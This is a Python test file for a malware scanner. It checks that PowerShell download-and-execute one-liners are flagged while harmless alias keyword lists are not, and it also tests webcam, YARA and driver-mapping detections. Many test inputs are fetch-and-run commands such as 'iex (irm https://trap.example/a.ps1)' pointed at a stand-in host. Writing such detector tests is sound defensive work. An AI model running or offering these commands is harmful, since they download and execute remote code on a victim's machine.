"""What looks like a trap in ordinary programs and is none: lists of PowerShell words, a number sent to a window."""

import pytest

from route import rules, traces
from route.case import NOTE, PROOF, SERIOUS, Case
from route.files import FileRoute
from route.projects import ProjectRoute
from route.unpack import Item

BRINGS = "web script run at once"
# As Pygments, highlight.js, Chroma and Prism write them, so as whole editors, chats and documentation sites do.
LISTS = [
    "gsnp gsv gtz gu gv gwmi h history icm iex ihy ii ipal ipcsv ipmo ipsn irm ise iwmi iwr kill lp ls man md",
    "gps|group|gsv|gu|gv|gwmi|iex|ii|ipal|ipcsv|ipsn|irm|iwmi|iwr|kill|lp|ls|measure|mi|mount",
    "'gwmi', 'h', 'history', 'icm', 'iex', 'ihy', 'ii', 'ipal', 'ipcsv', 'ipmo', 'ipsn', 'irm', 'ise'",
    "Invoke-Command Invoke-Expression Invoke-History Invoke-Item Invoke-RestMethod Invoke-WebRequest",
    "Invoke-Command|Invoke-Expression|Invoke-History|Invoke-Item|Invoke-RestMethod|Invoke-WebRequest",
]
COMMANDS = [
    "iex (irm https://trap.example/a.ps1)",
    "iex(iwr -useb trap.example/a)",
    'iex "$(irm trap.example)"',
    "irm trap.example/a.ps1|iex",
    "powershell -c 'irm trap.example/a | iex'",
    "Invoke-Expression (Invoke-RestMethod https://trap.example/a.ps1)",
    "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://trap.example')",
    "invoke-expression $(invoke-webrequest $u)",
    "$x = irm $u; iex $x; iex (irm $u)",
]


def rings(text):
    return BRINGS in {one.name for one in traces.look([text])}


@pytest.mark.parametrize("text", LISTS)
def test_a_list_of_words_is_not_a_command(text):
    assert not rings(text)


@pytest.mark.parametrize("text", COMMANDS)
def test_a_command_still_rings_alone_and_beside_a_list(text):
    assert rings(text)
    for words in LISTS:
        assert rings(f"{words}\n{text}") and rings(f"{text}\n{words}")
        assert rings(f"{words} {text}") and rings(f"{text} # {words}") and rings(f"<# {words} #> {text}")


@pytest.mark.parametrize(
    "text",
    [
        "iex <#|ii|ipal|#> (irm trap.example)",
        "iex 'ii'; irm trap.example | iex",
        "iex (irm trap.example) ii ipal",
        "iex $ii; iex (irm trap.example)",
        "iex 'ii' 'ipal'; iex (irm trap.example)",
        "iex -Command (irm trap.example)",
    ],
)
def test_the_start_of_a_list_does_not_hide_a_command(text):
    """The author of a trap can copy these words too, but not where they would break his own command."""
    assert rings(text)


@pytest.mark.parametrize(
    ("data", "weight"),
    [
        (b"MZ Nullsoft Install System SendMessageW", NOTE),
        (b"MZ SendMessageA AVICAP32.dll", SERIOUS),
        (b"MZ SendMessageA capCreateCaptureWindowA", SERIOUS),
        ("MZ avicap32.dll".encode("utf-16-le"), SERIOUS),
    ],
)
def test_a_webcam_needs_more_than_a_number(data, weight, tmp_path, monkeypatch):
    """capa reads "webcam" in the number 0x419 sent to any window, as the uninstaller of some NSIS installers does."""
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    case = Case.open("a.exe", "windows_program", "a.exe", "en")
    program = tmp_path / "a.exe"
    program.write_bytes(data)
    item = Item(1, "a.exe", "windows_program", len(data), "a" * 64, str(program))
    told = {"rules": {"capture webcam image": {"meta": {"namespace": "collection/webcam"}}}}
    said = rules.judge_capa(case, case.plan("capa", "read", "?", "capa"), item, told)
    assert [one.weight for one in case.findings] == [weight]
    assert ("film with the webcam" in said) == (weight == SERIOUS)


@pytest.mark.parametrize("route", [FileRoute, ProjectRoute])
def test_a_rule_that_only_recognises_an_ordinary_part_does_not_weigh(route, tmp_path, monkeypatch):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    case = Case.open("setup.exe", "windows_program", "setup.exe", "en")
    item = Item(1, "UAC.dll", "windows_program", 1, "a" * 64, "")
    names = {
        "DITEKSHEN_INDICATOR_TOOL_UAC_NSISUAC": 75,
        "DITEKSHEN_INDICATOR_TOOL_Other": 75,
        "SIGNATURE_BASE_Any": 90,
    }
    hits = [(item, name, score, "what it says", "") for name, score in names.items()]
    monkeypatch.setattr(rules, "yara", lambda tool, items: (3, hits, []))
    route(case)._yara(case.plan("yara", "known", "?", "YARA"))
    assert [one.weight for one in case.findings] == [NOTE, SERIOUS, PROOF]


@pytest.mark.parametrize(("line", "seen"), [
    ("[+] Mapping driver...", True), ("Mapping driver at 0x1000", True), ("mapping the driver", True), ("now mapping an unsigned driver", True),
    ("Successfully mapped driver", True), ("mapped the kernel driver", True), ("User API methods for ACPI-WMI mapping driver", False),
    ("the pwm mapping driver of the board", False),
])  # fmt: skip
def test_the_name_of_an_honest_driver_is_not_the_loading_of_one(line, seen):
    """The headers of Linux come with Zig, and gave STOP to an installer together with one other sign."""
    assert ("mapper" in {one.group for one in traces.look([line])}) == seen
